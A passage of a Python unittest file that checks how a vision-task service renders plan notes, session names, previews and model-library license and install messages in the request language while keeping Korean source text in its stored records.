        and join notes with periods (so a note starting with a capital letter does not follow a middle dot)."""
        import domains
        from tasks import attributes as A, planner
        with _Device(self.root, ready=False):
            made = self.svc.make_plan(self.task())
        plan = dict(made["plan"])
        side = {"messages": dict(self.svc.store.get_plan_side(plan["plan_id"], 1)["messages"])}
        long = KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.1"] * 150
        out = planner.with_unexpressed(plan, [long, "on the left"], side=side)
        self.assertIn(f"'{long}' / 'on the left'", out["quality"]["scope"])                  # the source text includes everything
        en = i18n.show(out, side=side["messages"], lang="en")["quality"]["scope"]
        self.assertIn("'" + KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.2"] * 59 + "…" + KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.3"] * 20 + "' / 'on the left'", en)          # other languages: 80 characters — keeps the head and the tail
        free = [({"attribute": "description", "value": "x" * 100}, {}), ({"attribute": "is_" + "y" * 60, "value": "true"}, {})]
        q = planner._free_quality({"confirmed": False, "basis": "none", "scope": KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.4"]}, free)
        self.assertIn("'description = " + "x" * 100 + "' · 'is_" + "y" * 60 + " = true'", i18n.source_text(q["scope"]))
        self.assertIn("'description = " + "x" * 44 + "…" + "x" * 15 + "' · 'is_" + "y" * 26 + "…" + "y" * 10 + " = true'", q["scope"].text("en"))
        same = [({"attribute": "description", "value": "a" * 50 + m + "a" * 50}, {}) for m in "XY"]     # two values that differ only in the middle — shortening makes them equal
        q = planner._free_quality({"confirmed": False, "basis": "none", "scope": KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.5"]}, same)
        self.assertIn("'description = " + "a" * 50 + "X" + "a" * 50 + "' · 'description = " + "a" * 50 + "Y" + "a" * 50 + "'", q["scope"].text("en"))   # then they are not shortened
        side2 = {"messages": dict(self.svc.store.get_plan_side(plan["plan_id"], 1)["messages"])}
        out2 = planner.with_unexpressed(plan, ["b" * 70 + m + "b" * 70 for m in "XY"], side=side2)   # the differing character is in the middle that shortening drops
        self.assertIn("'" + "b" * 70 + "X" + "b" * 70 + "' / '" + "b" * 70 + "Y" + "b" * 70 + "'",
                      i18n.show(out2, side=side2["messages"], lang="en")["quality"]["scope"])        # uncaptured parts are not shortened either if shortening makes them equal
        self.assertEqual(planner._short("a" * 58 + "…" + "b" * 30, 80), "a" * 58 + "…" + "b" * 20)    # ellipses at cut spots do not double up
        self.assertEqual(planner._short(KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.6"], 80), KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.7"])
        g = domains.load("urban_street")["targets"]["person"]["groups"]
        conds = [({"condition_id": cid, "attribute": a, "operator": "equals", "value": v}, A.resolve("person", a, v, g)[0])
                 for cid, a, v in (("w", "gender", "woman"), ("h", "headwear.color", "red"))]
        q = planner._attr_quality("person", conds, False, nodes=[{"block": "attribute.clip", "params": {}}])   # no re-verifier + unreliable label — two notes
        ko, en = i18n.source_text(q["scope"]), q["scope"].text("en")
        self.assertIn(KO["PlanSentencesFollowTheRequestLanguage.test_other_languages_shorten_long_user_values_and_join_notes_as_sentences.8"], ko)
        self.assertIn("so they come out as 'unknown'. The thresholds for the gender conditions", en)
        self.assertIn("runs the measured path. Labels without a measurement", en)

    def test_korean_longer_than_the_contract_is_not_cut_and_fails_as_before(self):
        from tasks import planner
        side = {}
        long_m = i18n.Msg("plan.need.library_weights_missing", model="m" * 4100)
        out = planner._keep_sentences({"readiness": {"reasons": [{"message": long_m}]}}, side)
        self.assertEqual(out["readiness"]["reasons"][0]["message"], long_m.text("ko"))      # the source text is not cut — the contract check rejects it (as in the original code)
        self.assertNotIn("cut", side["messages"]["readiness.reasons.0.message"])

    def test_measurement_texts_in_the_metrics_follow_the_request_language(self):
        import re
        from tasks import planner
        top = {"condition_id": "g1", "role_id": "o", "kind": "attribute", "attribute": "gender", "operator": "equals", "value": "woman"}
        idc = {"condition_id": "i1", "role_id": "o", "kind": "attribute", "attribute": "identity", "operator": "equals", "value": "person_0123456789ab"}
        res = (lambda v, live=False: {"person_id": "person_0123456789ab", "references": [{"ref_id": "ref_0123456789ab", "image_sha256": "33" * 32}],
                                      "collected_excluded": 0, "models_ready": True})
        task = {"spec_version": "efantas.task/v0", "task_id": "t", "request": "r", "action": "find", "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                "roles": [{"role_id": "o", "concept": "person"}], "conditions": [top, idc], "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "o"},
                "constraints": {}, "match": {"semantics": "strict", "expr": {"op": "all", "args": [{"op": "condition", "condition_id": "g1"},
                                                                                                  {"op": "condition", "condition_id": "i1"}]}}}
        side = {}
        with _Device(self.root, ready=False):                                    # no re-verifier → the gender criterion is 'judged without a re-verifier'
            plan, _ = planner.build(task, "0" * 64, self.inp, "plan_metrics", 1, resolve_identity=res, side=side)
        ko = plan["quality"]["metrics"]
        en = i18n.show(plan, side=side["messages"], lang="en")["quality"]["metrics"]
        self.assertTrue(any(v == KO["PlanSentencesFollowTheRequestLanguage.test_measurement_texts_in_the_metrics_follow_the_request_language.1"] for v in ko.values()), ko)
        self.assertTrue(any(v == "unmeasured(judged without the verifier)" for v in en.values()), en)
        texts = [k for k in ko if k.startswith("identity_") and k.endswith("_text")]
        self.assertTrue(texts)
        for k in texts:
            self.assertRegex(ko[k], self.HANGUL)
            self.assertNotRegex(en[k], self.HANGUL)
        self.assertEqual([k for k, v in en.items() if isinstance(v, str) and re.search(self.HANGUL, v)], [])
        dotted = planner._keep_sentences({"quality": {"scope": "s", "metrics": {"c.1:gender=woman": i18n.Msg("plan.metric.unmeasured_without_verifier")}}}, {})
        self.assertEqual(dotted["quality"]["metrics"]["c.1:gender=woman"], KO["PlanSentencesFollowTheRequestLanguage.test_measurement_texts_in_the_metrics_follow_the_request_language.2"])   # a spot whose key contains a dot gets only the source text (cannot be found again by path)

    def test_a_sentence_outside_the_sentence_fields_is_a_bug(self):
        from tasks import planner
        with self.assertRaises(ValueError):
            planner._keep_sentences({"nodes": [{"params": {"label": i18n.Msg("plan.scope.unmeasured")}}]}, {})
        side = {}
        out = planner._keep_sentences({"readiness": {"reasons": [{"message": i18n.Msg("plan.need.runtime_missing")}]}, "quality": {"scope": KO["PlanSentencesFollowTheRequestLanguage.test_a_sentence_outside_the_sentence_fields_is_a_bug.1"]}}, side)
        self.assertEqual(out["readiness"]["reasons"][0]["message"], KO["PlanSentencesFollowTheRequestLanguage.test_a_sentence_outside_the_sentence_fields_is_a_bug.2"])
        self.assertEqual((sorted(side["messages"]), side["facts"]), (["readiness.reasons.0.message"], {"excluded_references": 0}))


class SessionNamesFollowTheRequestLanguage(unittest.TestCase):
    """Live session names (App PC screen · Camera (…) · Window: … · Screen region (…)) and session guidance sentences go out in the request language.
    Session · input records keep the source (Korean) name as is, with the ids and values in a side field — session lookup · list · stop · input lookup · run labels · quick answers · plan sentences render them."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_sess_"))
        cls.svc = TaskService(root=cls.root / "svc", server_instance_id="srv_i18n_sess")

    @classmethod
    def tearDownClass(cls):
        import shutil
        cls.svc.sessions.stop_all()
        shutil.rmtree(cls.root, ignore_errors=True)

    def tearDown(self):
        self.svc.sessions.stop_all()

    @staticmethod
    def in_lang(lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def test_every_session_name_keeps_its_korean_text_and_has_an_english_one(self):
        from tasks import sessions
        clip = self.root / KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.1"]
        clip.write_bytes(b"x")
        old = sessions._backend, sessions.monitors, sessions.windows
        sessions._backend = lambda: ({"available": True, "type": "x11", "display": ":9"}, None)
        sessions.monitors = lambda disp: [{"index": 0, "name": "HDMI-1", "primary": True, "rect": [0, 0, 1920, 1080]}]
        sessions.windows = lambda disp: [{"window_id": "0x1a", "title": KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.2"] + KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.3"] * 80}]
        try:
            cases = ((("camera", {"from": "app"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.4"], "App PC camera"),
                     (("camera", {"from": "app", "label": KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.5"]}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.6"], KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.7"]),
                     (("screen", {"from": "app"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.8"], "App PC screen"),
                     (("screen", {"from": "app", "label": KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.9"]}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.10"], KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.11"]),   # braces inside a value are not expanded again
                     (("camera", {"file": str(clip)}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.12"], KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.13"]),
                     (("camera", {"device": "rtsp://cam.local/1"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.14"], "Camera (rtsp://cam.local/1)"),
                     (("screen", {"mode": "full", "monitor": "all"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.15"], "Full screen (all monitors)"),
                     (("screen", {"mode": "full"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.16"], "Full screen (HDMI-1)"),
                     (("screen", {"mode": "window", "window_id": "0x1a"}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.17"] + KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.18"] * 54, KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.19"] + KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.20"] * 54),   # titles up to 60 characters
                     (("screen", {"mode": "region", "rect": [10, 20, 640, 480]}), KO["SessionNamesFollowTheRequestLanguage.test_every_session_name_keeps_its_korean_text_and_has_an_english_one.21"], "Screen region (640×480 @ 10,20)"))
            for (kind, src), ko, en in cases:
                _, name = sessions.normalize(kind, src)
                self.assertIsInstance(name, i18n.Msg, ko)
                self.assertEqual((name.text("ko"), name.text("en"), name.text("ja")), (ko, en, en), ko)
        finally:
            sessions._backend, sessions.monitors, sessions.windows = old

    def test_session_and_input_answers_follow_the_request_language_but_records_stay_korean(self):
        from tasks import quick_answer
        body = {"kind": "screen", "source": {"from": "app", "label": KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.1"], "mode": "full"}, "fps": 10, "buffer_s": 5, "consent": {"capture": True}}
        out = self.in_lang("en", lambda: self.svc.start_session(body))
        s, sid, iid = out["session"], out["session"]["session_id"], out["session"]["input_id"]
        self.assertEqual(s["label"], KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.2"])
        self.assertNotIn(i18n.SIDE, json.dumps(out))
        self.assertFalse(HANGUL.search(out["ingest"]["note"]), out["ingest"]["note"])
        self.assertEqual(self.svc.sessions.recs[sid]["label"], KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.3"])                       # the session record is source text
        meta = self.svc.store.get_input(iid)
        self.assertEqual((meta["name"], sorted(meta[i18n.SIDE])), (KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.4"], ["name"]))     # the input record too: source text + side field
        for lang, want in (("ko", KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.5"]), ("en", KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.6"]), ("ja", KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.7"])):
            got = self.in_lang(lang, lambda: (self.svc.get_session(sid), self.svc.list_sessions()["sessions"], self.svc.get_input(iid),
                                              self.svc.run_labels([{"run_id": "r1", "task_id": "none", "input_ids": [iid]}])["r1"]["inputs"][0]))
            self.assertEqual((got[0]["label"], [x["label"] for x in got[1] if x["session_id"] == sid], got[2]["name"], got[3]["name"]), (want, [want], want, want), lang)
            self.assertNotIn(i18n.SIDE, json.dumps(got), lang)
            what = self.in_lang(lang, lambda: i18n.text_of(quick_answer._plan(self.svc, self.svc.store.get_input(iid), None)["what"]))
            self.assertIn(f"({want})", what, lang)
        self.assertEqual(self.svc.get_input(iid), {k: v for k, v in meta.items() if k not in ("file", i18n.SIDE)})   # the Korean response is the same as in the original code
        stopped = self.in_lang("en", lambda: self.svc.stop_session(sid, {}))["session"]
        self.assertEqual((stopped["state"], stopped["label"]), ("stopped", KO["SessionNamesFollowTheRequestLanguage.test_session_and_input_answers_follow_the_request_language_but_records_stay_korean.8"]))
        self.assertNotIn(i18n.SIDE, json.dumps(stopped))

    def test_a_server_captured_session_is_named_in_the_request_language_too(self):
        import cv2
        import numpy as np
        clip = self.root / "cam.mp4"
        vw = cv2.VideoWriter(str(clip), cv2.VideoWriter_fourcc(*"mp4v"), 10, (64, 48))
        for i in range(30):
            vw.write(np.full((48, 64, 3), i * 8, np.uint8))
        vw.release()
        s = self.in_lang("en", lambda: self.svc.start_session({"kind": "camera", "source": {"file": str(clip), "loop": True}, "fps": 10, "buffer_s": 5,
                                                                "consent": {"capture": True}}))["session"]   # the helper process reads the file at real-time speed
        self.assertEqual(s["label"], "Camera (file playback: cam.mp4)")
        self.assertEqual((self.svc.sessions.recs[s["session_id"]]["label"], self.svc.store.get_input(s["input_id"])["name"]), (KO["SessionNamesFollowTheRequestLanguage.test_a_server_captured_session_is_named_in_the_request_language_too.1"],) * 2)
        self.assertEqual(self.in_lang("en", lambda: self.svc.get_input(s["input_id"]))["name"], "Camera (file playback: cam.mp4)")
        self.assertEqual(self.in_lang("en", lambda: self.svc.stop_session(s["session_id"], {}))["session"]["label"], "Camera (file playback: cam.mp4)")

    def test_a_source_that_cannot_be_written_is_refused_before_anything_opens(self):
        from tasks import quick_answer, sessions
        from tasks.service import ServiceError
        clip = self.root / "cam_x.mp4"
        clip.write_bytes(b"x")
        left = lambda: sorted(p.name for p in self.svc.sessions.root.glob("sess_*"))    # only this process's buffers — sessions of the production server · tests running in parallel are not counted
        before, recs = left(), set(self.svc.sessions.recs)
        for kind, src in (("screen", {"from": "app", "label": "a\ud800b"}), ("camera", {"file": str(clip) + "\udcff"}), ("camera", {"device": "rtsp://cam/\ud800"}),
                          ("camera", {"device": ["\ud800"]}), ("camera", {"from": "app", "mode": "\ud800"}), ("camera", {"device": float("nan")}),
                          ("camera", {"device": [float("inf")]})):                                   # NaN · infinity cannot be written to records and responses (JSON) either
            with self.assertRaises(ServiceError) as cm:                     # an unpaired surrogate in a session record breaks every later session lookup · list
                self.svc.start_session({"kind": kind, "source": src, "fps": 10, "buffer_s": 5, "consent": {"capture": True}})
            self.assertEqual((cm.exception.code, cm.exception.status), ("source_invalid", 400), src)
            self.assertFalse(HANGUL.search(self.in_lang("en", lambda: cm.exception.text())))
        with self.assertRaises(ServiceError) as cm:                         # the app always sends command_id — 400, not 500, even where the fingerprint is taken
            self.svc.start_session({"kind": "screen", "source": {"from": "app", "label": "a\ud800"}, "consent": {"capture": True}, "command_id": "cmd_" + "c" * 32})
        self.assertEqual((cm.exception.code, cm.exception.status), ("bad_request", 400))
        self.assertEqual((left(), set(self.svc.sessions.recs)), (before, recs))     # nothing was opened
        json.dumps(self.svc.list_sessions(), ensure_ascii=False, allow_nan=False).encode("utf-8")
        old = sessions.subprocess.Popen

        def fail(*a, **k):
            raise OSError("no helper")
        sessions.subprocess.Popen = fail                                       # the helper could not be launched — no buffer folder is left behind
        try:
            with self.assertRaises(OSError):
                self.svc.sessions.start("camera", {"file": str(clip)})
        finally:
            sessions.subprocess.Popen = old
        self.assertEqual((left(), set(self.svc.sessions.recs)), (before, recs))
        spawned, real_now = [], sessions.device.now

        def started(*a, **k):                                                  # the helper started but failed before becoming a session — what was started is cleaned up
            spawned.append(old(["sleep", "30"], start_new_session=True))
            return spawned[-1]

        def broken():
            raise RuntimeError("clock")
        sessions.subprocess.Popen, sessions.device.now = started, broken
        try:
            with self.assertRaises(RuntimeError):
                self.svc.sessions.start("camera", {"file": str(clip)})
        finally:
            sessions.subprocess.Popen, sessions.device.now = old, real_now
        self.assertIsNotNone(spawned[0].wait(timeout=5))
        self.assertEqual((left(), set(self.svc.sessions.recs)), (before, recs))
        bare = {"input_id": "in_x", "kind": "camera", "origin": "session", "session_id": "sess_x"}  # a live input without a name (old record) — Korean as before, other languages get the kind
        self.assertEqual([self.in_lang(lg, lambda: i18n.text_of(quick_answer._plan(self.svc, bare, None)["what"])) for lg in ("ko", "en")],
                         [KO["SessionNamesFollowTheRequestLanguage.test_a_source_that_cannot_be_written_is_refused_before_anything_opens.1"], "One frame of the current scene of this session (camera)"])

    def test_an_input_name_changed_after_it_was_kept_is_shown_as_written(self):
        out = self.svc.start_session({"kind": "camera", "source": {"from": "app"}, "fps": 10, "buffer_s": 5, "consent": {"capture": True}})
        iid = out["session"]["input_id"]
        meta = self.svc.store.get_input(iid)
        self.svc.store.put_input({**meta, "name": KO["SessionNamesFollowTheRequestLanguage.test_an_input_name_changed_after_it_was_kept_is_shown_as_written.1"]})                                  # a spot whose fingerprint does not match keeps its written text
        self.assertEqual(self.in_lang("en", lambda: self.svc.get_input(iid))["name"], KO["SessionNamesFollowTheRequestLanguage.test_an_input_name_changed_after_it_was_kept_is_shown_as_written.2"])
        self.svc.store.put_input({k: v for k, v in meta.items() if k != i18n.SIDE})                    # an old record without a side field also stays as is
        self.assertEqual(self.in_lang("en", lambda: self.svc.get_input(iid))["name"], KO["SessionNamesFollowTheRequestLanguage.test_an_input_name_changed_after_it_was_kept_is_shown_as_written.3"])

    def test_session_guides_and_the_preview_follow_the_request_language(self):
        import numpy as np
        from tasks import session_capture, sessions
        en = self.in_lang("en", self.svc.session_sources)
        ko = self.in_lang("ko", self.svc.session_sources)
        texts = lambda d: [d["camera"]["also"], d["app"]["how"], d["app"]["note"], d["app"]["ingest"]["note"], d["storage"]]
        self.assertEqual([bool(HANGUL.search(t)) for t in texts(en)], [False] * 5, texts(en))
        self.assertEqual(texts(ko), [i18n.t(k, "ko", **kw) for k, kw in (("session.sources.camera_also", {}), ("session.sources.app_how", {}), ("session.sources.app_note", {}),
                                                                         ("session.ingest.note", {"stall_s": f"{sessions.STALL_S:g}", "gone_s": f"{sessions.APP_GONE_S:g}"}),
                                                                         ("session.sources.storage", {}))])
        self.assertTrue(texts(ko)[3].endswith(f"{sessions.STALL_S:g}{KO['SessionNamesFollowTheRequestLanguage.test_session_guides_and_the_preview_follow_the_request_language.1']}{sessions.APP_GONE_S:g}{KO['SessionNamesFollowTheRequestLanguage.test_session_guides_and_the_preview_follow_the_request_language.2']}"))

        class FakeScreen:
            def __init__(self, src):
                self.rect = src["rect"]

            def read(self):
                return np.full((1080, 1920, 3), 60, np.uint8)
        old = sessions._backend, sessions.monitors, session_capture.Screen, list(sessions._preview_times)
        sessions._backend = lambda: ({"available": True, "type": "x11", "display": ":9"}, None)
        sessions.monitors = lambda disp: [{"index": 0, "name": "HDMI-1", "primary": True, "rect": [0, 0, 1920, 1080]}]
        session_capture.Screen = FakeScreen
        sessions._preview_times[:] = []
        try:
            body = {"source": {"mode": "full"}, "consent": {"capture": True}}
            _, info_en = self.in_lang("en", lambda: self.svc.session_preview(body))
            _, info_ko = self.in_lang("ko", lambda: self.svc.session_preview(body))
            json.dumps(info_en)                                                                      # goes out as a header (JSON) — would break here if a message were left in it
            self.assertEqual((info_en["label"], info_ko["label"]), ("Full screen (HDMI-1)", KO["SessionNamesFollowTheRequestLanguage.test_session_guides_and_the_preview_follow_the_request_language.3"]))
            self.assertFalse(HANGUL.search(info_en["note"]))
            self.assertEqual(info_ko["note"], KO["SessionNamesFollowTheRequestLanguage.test_session_guides_and_the_preview_follow_the_request_language.4"])
        finally:
            sessions._backend, sessions.monitors, session_capture.Screen = old[0], old[1], old[2]
            sessions._preview_times[:] = old[3]

    def test_the_live_plan_names_the_session_in_the_request_language(self):
        out = self.svc.start_session({"kind": "camera", "source": {"from": "app", "label": KO["SessionNamesFollowTheRequestLanguage.test_the_live_plan_names_the_session_in_the_request_language.1"]}, "fps": 10, "buffer_s": 5, "consent": {"capture": True}})
        iid = out["session"]["input_id"]
        self.svc.put_task({"spec_version": "efantas.task/v0", "task_id": "t_sess_live", "request": "r", "action": "count", "inputs": [{"input_id": iid, "kind": "camera"}],
                           "roles": [{"role_id": "person", "concept": "person"}], "conditions": [], "aggregate": {"kind": "count", "of": "person", "scope": "unique_tracks"},
                           "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "person"}, "constraints": {"execution": "local"}})
        with _Device(self.root, ready=True):
            made = self.svc.make_plan("t_sess_live")
        stored = made["plan"]["quality"]["scope"]
        self.assertTrue(stored.startswith(KO["SessionNamesFollowTheRequestLanguage.test_the_live_plan_names_the_session_in_the_request_language.2"]), stored)                  # the plan document is source text as is
        en = self.in_lang("en", lambda: self.svc.shown_plan(self.svc.get_plan(made["plan"]["plan_id"])))["plan"]["quality"]["scope"]
        self.assertTrue(en.startswith(KO["SessionNamesFollowTheRequestLanguage.test_the_live_plan_names_the_session_in_the_request_language.3"]), en)


class ModelLibrarySentencesFollowTheRequestLanguage(unittest.TestCase):
    """Sentences of the model library · ONNX check · download · install preparation and license notices (text the user confirms) go out in the request language.
    The registry · command records keep the source text (Korean) as is — the receipt's ids and values go in a side field (receipt_msgs), rendered in that request's language on lookup · resend."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_lib_"))
        cls.old_env = os.environ.get("EFANTAS_EXTRA_MODELS")
        os.environ["EFANTAS_EXTRA_MODELS"] = str(cls.root / "extra" / "extra_detectors.json")
        cls.svc = TaskService(root=cls.root / "svc", server_instance_id="srv_i18n_lib")

    @classmethod
    def tearDownClass(cls):
        import shutil
        if cls.old_env is None:
            os.environ.pop("EFANTAS_EXTRA_MODELS", None)
        else:
            os.environ["EFANTAS_EXTRA_MODELS"] = cls.old_env
        shutil.rmtree(cls.root, ignore_errors=True)

    @staticmethod
    def in_lang(lang, fn):
        tok = i18n.use(lang)
        try:
            return fn()
        finally:
            i18n.reset(tok)

    def model(self, name, **kw):
        from tasks.test_onnx_det import make_model, raw_out
        return make_model(self.root / name, raw_out([(32, 32, 20, 10, 0, 0.9)], 3), names=["pothole", "crack", "dent"], **kw)

    def error(self, lang, fn):
        from tasks.service import ServiceError
        with self.assertRaises(ServiceError) as cm:
            self.in_lang(lang, fn)
        e = cm.exception
        return e.code, self.in_lang(lang, e.text), self.in_lang(lang, lambda: i18n.resolve(e.details))

    def test_the_license_notice_is_read_in_the_request_language(self):
        from tasks import model_library as ml
        n = ml.license_notice("apache-2.0", "AGPL-3.0 License (https://example.org/license)")
        ko = (KO["ModelLibrarySentencesFollowTheRequestLanguage.test_the_license_notice_is_read_in_the_request_language.1"])
        self.assertEqual(i18n.source_text(n["text"]), ko)                                   # the same text as in the original code
        en = n["text"].text("en")
        self.assertTrue(en.startswith("License of this model: the repository says 'apache-2.0', the file says 'AGPL-3.0 License (https://example.org/license)'. AGPL-3.0 and GPL-3.0"), en)
        self.assertIn("You are responsible for checking and following the terms of use. (This is not legal advice.)", en)
        self.assertFalse(HANGUL.search(en))
        unclear = ml.license_notice(None)["text"]
        self.assertEqual((unclear.text("en")[:62], HANGUL.search(unclear.text("en"))), ("License of this model: no license stated in the repository. It", None))
        agpl = self.model("agpl.onnx", meta={"license": "AGPL-3.0"})
        code, msg, det = self.error("en", lambda: self.svc.install_extra_model({"path": agpl, "concept": "pothole"}))
        self.assertEqual((code, det["consent_key"], det["notice"]["version"]), ("consent_required", "license_notice_copyleft", ml.NOTICE_VERSION))
        self.assertTrue(msg.startswith(det["notice"]["text"]) and msg.endswith("Read and confirm this notice, then send the request again; the confirmation is tied to this notice's version, file and text (consent.license_notice_copyleft)."), msg)
        self.assertFalse(HANGUL.search(msg))
        code, msg, det = self.error("ko", lambda: self.svc.install_extra_model({"path": agpl, "concept": "pothole"}))
        self.assertTrue(msg.endswith(KO["ModelLibrarySentencesFollowTheRequestLanguage.test_the_license_notice_is_read_in_the_request_language.2"]), msg)

    def test_file_checks_and_install_errors_follow_the_request_language(self):
        from tasks.test_onnx_det import make_model, raw_out
        fn = self.model("fn.onnx", functions=True)
        nameless = make_model(self.root / "nameless.onnx", raw_out([(32, 32, 20, 10, 0, 0.9)], 2))
        ok = {"license_notice_copyleft": True, "license_notice_unclear": True}                 # cases where the check blocks before the notice (old form — not a confirmation in step 2)
        good = self.model("good.onnx")
        _, _, gd = self.error("ko", lambda: self.svc.install_extra_model({"path": good, "concept": "pothole"}))   # cases blocked after the notice use the confirmation bound to that notice
        bound = {gd["consent_key"]: {"version": gd["notice"]["version"], "target": gd["notice"]["target"],
                                     "text_sha256": __import__("hashlib").sha256(gd["notice"]["text"].encode("utf-8")).hexdigest()}}
        cases = (({"path": fn, "concept": "pothole", "consent": ok}, "onnx_not_allowed", "The file defines its own functions — only files made of standard operators are accepted.",
                  KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.1"]),          # a sentence produced by the child process (its id and values come across)
                 ({"path": nameless, "concept": "pothole", "consent": ok}, "labels_required",
                  "The file does not list its class names — send the list of names (labels) with it. Judging by the output shape there are 2 or 1 classes.",
                  KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.2"]),
                 ({"path": "rel/x.onnx", "concept": "pothole"}, "bad_path", "Give an absolute path on the server PC (the path is on the server PC, not on the app's PC).",
                  KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.3"]),
                 ({"path": good, "concept": "pothole", "label_map": {"zz": "pothole"}, "consent": bound}, "bad_label_map",
                  "A label in label_map is not in the model, or a target name has the wrong form: ['zz']", KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.4"]))
        for body, code, en, ko in cases:
            self.assertEqual(self.error("en", lambda: self.svc.install_extra_model(body))[:2], (code, en))
            self.assertEqual(self.error("ko", lambda: self.svc.install_extra_model(body))[:2], (code, ko))
        self.assertEqual(self.error("en", lambda: self.svc.setup_prepare({"item": "nope", "consent": {"download": True}}))[1][:47],
                         "This item cannot be downloaded here: nope (poss")
        self.assertEqual(self.error("en", lambda: self.svc.remove_extra_model("hf:nobody/none"))[:2], ("model_not_found", "Not a registered model: hf:nobody/none"))
        from tasks import onnx_det
        real_run = onnx_det.subprocess.run

        class Done:
            returncode, stderr = 0, ""

            def __init__(self, line):
                self.stdout = line + "\n"
        M = i18n.Msg                                                                         # does it render with no empty placeholders — before using a sentence sent by another process
        self.assertEqual([i18n.filled(x) for x in (M("onnx.ops_not_allowed", ops="X"), M("onnx.ops_not_allowed"), M("onnx.other_task", task=M("onnx.ops_not_allowed")),
                                                   M("onnx.other_task", task=M("onnx.task.pose")), i18n.forms("a", "b"), i18n.forms(None, "b"), i18n.source_clip(M("onnx.sparse"), 10),
                                                   M("text.source_clip", text=M("onnx.ops_not_allowed"), n=5), M("no.such.id"), M("no.such.id", KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.5"], x="1"), KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.6"])],
                         [True, False, False, True, True, False, True, False, False, True, True])
        full = (KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.7"], "The file uses operators that are not on the accepted list: X")
        for sent, msg, ko, en in (({"id": "onnx.ops_not_allowed"}, KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.8"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.9"], KO["ModelLibrarySentencesFollowTheRequestLanguage.test_file_checks_and_install_errors_follow_the_request_language.10"]),             # a message with missing values (a child of another version) — the text the child wrote as is
                                  ({"id": "onnx.ops_not_allowed", "params": {"ops": "X"}}, full[0], *full),
                                  ({"id": "onnx.ops_not_allowed", "params": {"ops": "X"}}, "onnx.ops_not_allowed", *full),   # the child could not read the message file — this process renders it
